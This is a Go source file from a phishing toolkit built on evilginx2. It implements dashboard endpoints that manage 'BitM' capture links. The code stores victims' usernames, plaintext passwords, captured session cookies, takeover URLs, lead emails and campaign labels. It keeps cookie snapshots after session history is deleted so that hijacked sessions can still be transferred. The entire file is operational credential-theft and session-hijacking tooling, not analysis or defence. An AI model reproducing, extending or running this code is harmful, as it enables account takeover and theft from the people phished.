package core

import (
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/kgretzky/evilginx2/database"
)

// saveBitmLinkFromSession snapshots a session's BitM capture link before its
// history row is deleted. The link registry is intentionally independent from
// session/cookie storage so clearing session history never breaks saved links.
func (ds *DashboardServer) saveBitmLinkFromSession(s *database.Session) {
	if ds == nil || ds.db == nil || s == nil {
		return
	}
	tok := strings.TrimSpace(s.Custom["bitm_token"])
	if tok == "" {
		return
	}
	cookieCount := bitmCookieCount(s.CookieTokens)
	if cookieCount <= 0 {
		return
	}
	if s.Phishlet == "dynamic" {
		st := strings.TrimSpace(s.Custom["verification_status"])
		if st != "verified" && st != "needs_review" {
			return
		}
	}
	link, _ := ds.db.GetBitmLink(tok)
	if link == nil {
		link = &database.BitmLink{Token: tok, Kind: "bitm", CreatedAt: s.CreateTime}
	}
	if link.Custom == nil {
		link.Custom = map[string]string{}
	}
	if s.Phishlet == "dynamic" {
		link.Kind = "dynamic"
		link.Phishlet = "dynamic"
	} else {
		if link.Kind == "" {
			link.Kind = "bitm"
		}
		if s.Phishlet != "" {
			link.Phishlet = s.Phishlet
		}
	}
	link.SessionId = s.SessionId
	link.SessionDbId = s.Id
	if s.Username != "" {
		link.Username = s.Username
	}
	if s.Password != "" {
		link.Password = s.Password
	}
	link.CookieCount = cookieCount
	link.LandingURL = s.LandingURL
	link.RemoteAddr = s.RemoteAddr
	link.UserAgent = s.UserAgent
	for k, v := range s.Custom {
		link.Custom[k] = v
	}
	if u := strings.TrimSpace(s.Custom["bitm_takeover_url"]); u != "" {
		link.TakeoverURL = u
	}
	if link.CreatedAt == 0 && s.CreateTime > 0 {
		link.CreatedAt = s.CreateTime
	}
	if s.UpdateTime > link.UpdatedAt {
		link.UpdatedAt = s.UpdateTime
	}
	if link.UpdatedAt == 0 {
		link.UpdatedAt = time.Now().Unix()
	}
	// Keep a durable cookie snapshot with the live link so local transfer still
	// works after the session row is deleted/cleared.
	if link.Custom == nil {
		link.Custom = map[string]string{}
	}
	if ds != nil {
		snapshotCookieLink(link, s.CookieTokens, ds.sessionTargetURL(s))
	}
	_ = ds.db.SaveBitmLink(link)
}

func (ds *DashboardServer) bitmLinkInScope(r *http.Request, link *database.BitmLink) bool {
	if link == nil {
		return false
	}
	fake := &database.Session{Phishlet: link.Phishlet, LandingURL: link.LandingURL}
	return ds.inScope(r, fake)
}

func (ds *DashboardServer) bitmLinkDTO(link *database.BitmLink) map[string]interface{} {
	if link == nil {
		return nil
	}
	token := strings.TrimSpace(link.Token)
	live := false
	if ds.hp != nil && ds.hp.bitm != nil {
		live = ds.hp.bitm.get(token) != nil
	}
	profile := false
	if ds.hp != nil && ds.hp.bitm != nil {
		if dir := ds.hp.bitm.bitmProfileDir(token); dir != "" {
			if st, err := os.Stat(dir); err == nil && st.IsDir() {
				profile = true
			}
		}
	} else if ds.cfg != nil {
		dir := filepath.Join(ds.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", token)
		if st, err := os.Stat(dir); err == nil && st.IsDir() {
			profile = true
		}
	}
	sessionExists := false
	if link.SessionId != "" && ds.db != nil {
		if _, err := ds.db.GetSessionBySid(link.SessionId); err == nil {
			sessionExists = true
		}
	}
	status := "archived"
	if link.Kind == "dynamic" {
		status = strings.TrimSpace(link.Custom["verification_status"])
		if status == "" {
			status = "pending"
		}
	} else if live {
		status = "live"
	} else if link.CookieCount > 0 {
		status = "verified"
	} else if profile {
		status = "saved"
	} else {
		status = "profile_missing"
	}
	if live && status == "profile_missing" {
		status = "live"
	}
	takeover := strings.TrimSpace(link.TakeoverURL)
	if takeover == "" {
		takeover = strings.TrimSpace(link.Custom["bitm_takeover_url"])
	}
	return map[string]interface{}{
		"token":          token,
		"kind":           link.Kind,
		"phishlet":       link.Phishlet,
		"username":       link.Username,
		"password":       link.Password,
		"provider_host":  link.Custom["provider_host"],
		"provider_label": link.Custom["provider_label"],
		"provider_url":   link.Custom["provider_url"],
		"campaign":       link.Custom["campaign"],
		"lead_email":     link.Custom["lead_email"],
		"landing_url":    link.LandingURL,
		"takeover_url":   takeover,
		"label":          link.Label,
		"status":         status,
		"live":           live,
		"profile_exists": profile,
		"session_exists": sessionExists,
		"can_transfer":   sessionExists || linkSnapshotCookieCount(link) > 0,
		"session_db_id":  link.SessionDbId,
		"cookie_count":   link.CookieCount,
		"created_at":     link.CreatedAt,
		"updated_at":     link.UpdatedAt,
	}
}

func (ds *DashboardServer) handleBitmLinks(w http.ResponseWriter, r *http.Request) {
	var links []*database.BitmLink
	if ds.hp != nil && ds.hp.bitm != nil {
		links = ds.hp.bitm.SyncBitmLinks()
	} else if ds.db != nil {
		links, _ = ds.db.ListBitmLinks()
	}
	out := []map[string]interface{}{}
	for _, link := range links {
		if !ds.bitmLinkInScope(r, link) {
			continue
		}
		out = append(out, ds.bitmLinkDTO(link))
	}
	writeJSON(w, 200, map[string]interface{}{"links": out, "total": len(out)})
}

func (ds *DashboardServer) handleBitmLinkDelete(w http.ResponseWriter, r *http.Request) {
	token := strings.TrimSpace(r.PathValue("token"))
	if token == "" {
		jsonErr(w, 400, "missing link token")
		return
	}
	link, err := ds.db.GetBitmLink(token)
	if err != nil || link == nil {
		jsonErr(w, 404, "capture link not found")
		return
	}
	if !ds.bitmLinkInScope(r, link) {
		jsonErr(w, 404, "capture link not found")
		return
	}
	if ds.hp != nil && ds.hp.bitm != nil {
		ds.hp.bitm.ForgetBitmLink(token)
	} else {
		_ = ds.db.DeleteBitmLink(token)
	}
	writeJSON(w, 200, map[string]string{"status": "deleted"})
}

func (ds *DashboardServer) handleBitmLinkLabel(w http.ResponseWriter, r *http.Request) {
	token := strings.TrimSpace(r.PathValue("token"))
	var payload struct {
		Label string `json:"label"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	link, err := ds.db.GetBitmLink(token)
	if err != nil || link == nil {
		jsonErr(w, 404, "capture link not found")
		return
	}
	if !ds.bitmLinkInScope(r, link) {
		jsonErr(w, 404, "capture link not found")
		return
	}
	link.Label = clampStr(payload.Label, 120)
	link.UpdatedAt = time.Now().Unix()
	if err := ds.db.SaveBitmLink(link); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]interface{}{"status": "saved", "link": ds.bitmLinkDTO(link)})
}

func (ds *DashboardServer) handleBitmLinksClear(w http.ResponseWriter, r *http.Request) {
	links, err := ds.db.ListBitmLinks()
	if err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	deleted := 0
	for _, link := range links {
		if !ds.bitmLinkInScope(r, link) {
			continue
		}
		if ds.hp != nil && ds.hp.bitm != nil {
			ds.hp.bitm.ForgetBitmLink(link.Token)
		} else {
			_ = ds.db.DeleteBitmLink(link.Token)
		}
		deleted++
	}
	writeJSON(w, 200, map[string]interface{}{"deleted": deleted})
}
